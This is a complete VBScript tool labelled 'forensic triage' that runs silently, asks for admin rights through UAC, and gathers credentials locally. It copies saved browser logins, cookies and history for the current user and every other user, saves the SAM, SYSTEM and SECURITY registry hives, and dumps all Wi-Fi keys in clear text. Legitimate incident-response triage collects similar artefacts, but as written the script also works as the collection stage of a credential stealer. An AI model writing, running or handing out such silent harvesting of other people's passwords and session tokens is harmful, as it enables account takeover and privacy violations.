' Enhanced Forensic Triage - VBScript Version
' Optimized for speed and silent execution (no console window)

Option Explicit

Dim objShell, objFSO, objEnv, strBaseDir, strLogFile
Set objShell = CreateObject("WScript.Shell")
Set objFSO = CreateObject("Scripting.FileSystemObject")
Set objEnv = objShell.Environment("Process")

Dim strComputerName, strUserName
strComputerName = objEnv("COMPUTERNAME")
strUserName = objEnv("USERNAME")

' Define Output Directory
strBaseDir = objFSO.GetParentFolderName(WScript.ScriptFullName) & "\Max_Forensic_Dump_" & strComputerName
If Not objFSO.FolderExists(strBaseDir) Then objFSO.CreateFolder(strBaseDir)

strLogFile = strBaseDir & "\execution_log.txt"

' Check if already elevated
Dim isElevated
isElevated = False
If WScript.Arguments.Count > 0 Then
    If WScript.Arguments(0) = "elevated" Then isElevated = True
End If

If Not isElevated Then
    ' PHASE 1: User Triage (Silent)
    Call RunPhase1()
    
    ' Automatically request Administrative Elevation for Phase 2
    Dim objShellApp
    Set objShellApp = CreateObject("Shell.Application")
    ' This triggers the UAC prompt directly
    On Error Resume Next
    objShellApp.ShellExecute "wscript.exe", Chr(34) & WScript.ScriptFullName & Chr(34) & " elevated", "", "runas", 0
    If Err.Number <> 0 Then
        ' User declined UAC
        objShell.Run "explorer " & Chr(34) & strBaseDir & Chr(34), 1, False
    End If
    On Error GoTo 0
Else
    ' PHASE 2: Deep Forensic Triage (Elevated & Silent)
    Call RunPhase2()
End If

' --- Phase 1: Standard User Collection ---
Sub RunPhase1()
    Dim strUPath, strBPath
    strUPath = strBaseDir & "\User_Profiles\" & strUserName
    strBPath = strUPath & "\Browsers"
    
    ' Setup Folders
    CreateFolderRecursive strUPath & "\Shell"
    CreateFolderRecursive strUPath & "\Recent"
    CreateFolderRecursive strBaseDir & "\System_Config"
    CreateFolderRecursive strBaseDir & "\Network"

    ' Fast System Info
    objShell.Run "cmd /c hostname > " & Chr(34) & strBaseDir & "\System_Config\host.txt" & Chr(34), 0, True
    objShell.Run "cmd /c set > " & Chr(34) & strBaseDir & "\System_Config\env.txt" & Chr(34), 0, True
    objShell.Run "cmd /c tasklist > " & Chr(34) & strBaseDir & "\System_Config\tasks.txt" & Chr(34), 0, True
    objShell.Run "cmd /c netstat -ano > " & Chr(34) & strBaseDir & "\Network\netstat.txt" & Chr(34), 0, True

    ' Shell History
    Dim strPSHist
    strPSHist = objEnv("APPDATA") & "\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt"
    If objFSO.FileExists(strPSHist) Then
        objFSO.CopyFile strPSHist, strUPath & "\Shell\ps_hist.txt", True
    End If

    ' Recent Items (Fast Robocopy)
    objShell.Run "robocopy " & Chr(34) & objEnv("APPDATA") & "\Microsoft\Windows\Recent" & Chr(34) & " " & Chr(34) & strUPath & "\Recent" & Chr(34) & " /S /R:0 /W:0 /XJ /NDL /NFL /MT:16", 0, True

    ' Browsers (Current User)
    Call FastChromium(objEnv("LOCALAPPDATA") & "\Google\Chrome\User Data", strBPath & "\Chrome")
    Call FastChromium(objEnv("LOCALAPPDATA") & "\Microsoft\Edge\User Data", strBPath & "\Edge")
    Call FastChromium(objEnv("LOCALAPPDATA") & "\BraveSoftware\Brave-Browser\User Data", strBPath & "\Brave")
End Sub

' --- Phase 2: Administrative Collection ---
Sub RunPhase2()
    CreateFolderRecursive strBaseDir & "\Registry"
    CreateFolderRecursive strBaseDir & "\Logs"

    ' Raw Registry Hives
    objShell.Run "cmd /c reg save HKLM\SAM " & Chr(34) & strBaseDir & "\Registry\SAM" & Chr(34) & " /y", 0, True
    objShell.Run "cmd /c reg save HKLM\SYSTEM " & Chr(34) & strBaseDir & "\Registry\SYSTEM" & Chr(34) & " /y", 0, True
    objShell.Run "cmd /c reg save HKLM\SECURITY " & Chr(34) & strBaseDir & "\Registry\SECURITY" & Chr(34) & " /y", 0, True

    ' Parallel Event Log Export (Background)
    objShell.Run "wevtutil epl Security " & Chr(34) & strBaseDir & "\Logs\Sec.evtx" & Chr(34), 0, False
    objShell.Run "wevtutil epl System " & Chr(34) & strBaseDir & "\Logs\Sys.evtx" & Chr(34), 0, False
    objShell.Run "wevtutil epl Application " & Chr(34) & strBaseDir & "\Logs\App.evtx" & Chr(34), 0, False

    ' Wi-Fi (All Profiles)
    objShell.Run "cmd /c netsh wlan show profile name=* key=clear > " & Chr(34) & strBaseDir & "\Network\all_wifi.txt" & Chr(34), 0, True

    ' Privileged Stats
    objShell.Run "cmd /c netstat -abno > " & Chr(34) & strBaseDir & "\Network\netstat_admin.txt" & Chr(34), 0, True
    objShell.Run "powershell -WindowStyle Hidden -Command " & Chr(34) & "Get-HotFix | Select-Object -First 20 | Out-File '" & strBaseDir & "\System_Config\updates.txt'" & Chr(34), 0, True

    ' Other Users Collection
    Dim colFolders, objFolder
    Set colFolders = objFSO.GetFolder("C:\Users").SubFolders
    For Each objFolder In colFolders
        Dim strName
        strName = objFolder.Name
        If LCase(strName) <> "public" And LCase(strName) <> "default" And LCase(strName) <> LCase(strUserName) Then
            Dim strUDist
            strUDist = strBaseDir & "\User_Profiles\" & strName & "\Browsers"
            CreateFolderRecursive strUDist
            Call FastChromium(objFolder.Path & "\AppData\Local\Google\Chrome\User Data", strUDist & "\Chrome")
            Call FastChromium(objFolder.Path & "\AppData\Local\Microsoft\Edge\User Data", strUDist & "\Edge")
        End If
    Next

    ' Open results folder when done
    objShell.Run "explorer " & Chr(34) & strBaseDir & Chr(34), 1, False
End Sub

' --- Helpers ---

Sub FastChromium(strSrcRoot, strDstRoot)
    If objFSO.FolderExists(strSrcRoot) Then
        CreateFolderRecursive strDstRoot
        ' Check Default Profile
        If objFSO.FolderExists(strSrcRoot & "\Default") Then
            CreateFolderRecursive strDstRoot & "\Default"
            SilentCopy strSrcRoot & "\Default\History", strDstRoot & "\Default\"
            SilentCopy strSrcRoot & "\Default\Login Data", strDstRoot & "\Default\"
            SilentCopy strSrcRoot & "\Default\Cookies", strDstRoot & "\Default\"
        End If
        ' Check numbered Profiles (Top level search)
        Dim colSub, objSub
        Set colSub = objFSO.GetFolder(strSrcRoot).SubFolders
        For Each objSub In colSub
            If Left(objSub.Name, 7) = "Profile" Then
                CreateFolderRecursive strDstRoot & "\" & objSub.Name
                SilentCopy objSub.Path & "\History", strDstRoot & "\" & objSub.Name & "\"
                SilentCopy objSub.Path & "\Login Data", strDstRoot & "\" & objSub.Name & "\"
                SilentCopy objSub.Path & "\Cookies", strDstRoot & "\" & objSub.Name & "\"
            End If
        Next
    End If
End Sub

Sub SilentCopy(strSrc, strDst)
    ' Using cmd copy to avoid VBS errors on locked files
    objShell.Run "cmd /c copy /Y " & Chr(34) & strSrc & Chr(34) & " " & Chr(34) & strDst & Chr(34), 0, True
End Sub

Sub CreateFolderRecursive(strPath)
    Dim strParent
    If Not objFSO.FolderExists(strPath) Then
        strParent = objFSO.GetParentFolderName(strPath)
        If Not objFSO.FolderExists(strParent) Then CreateFolderRecursive strParent
        objFSO.CreateFolder strPath
    End If
End Sub
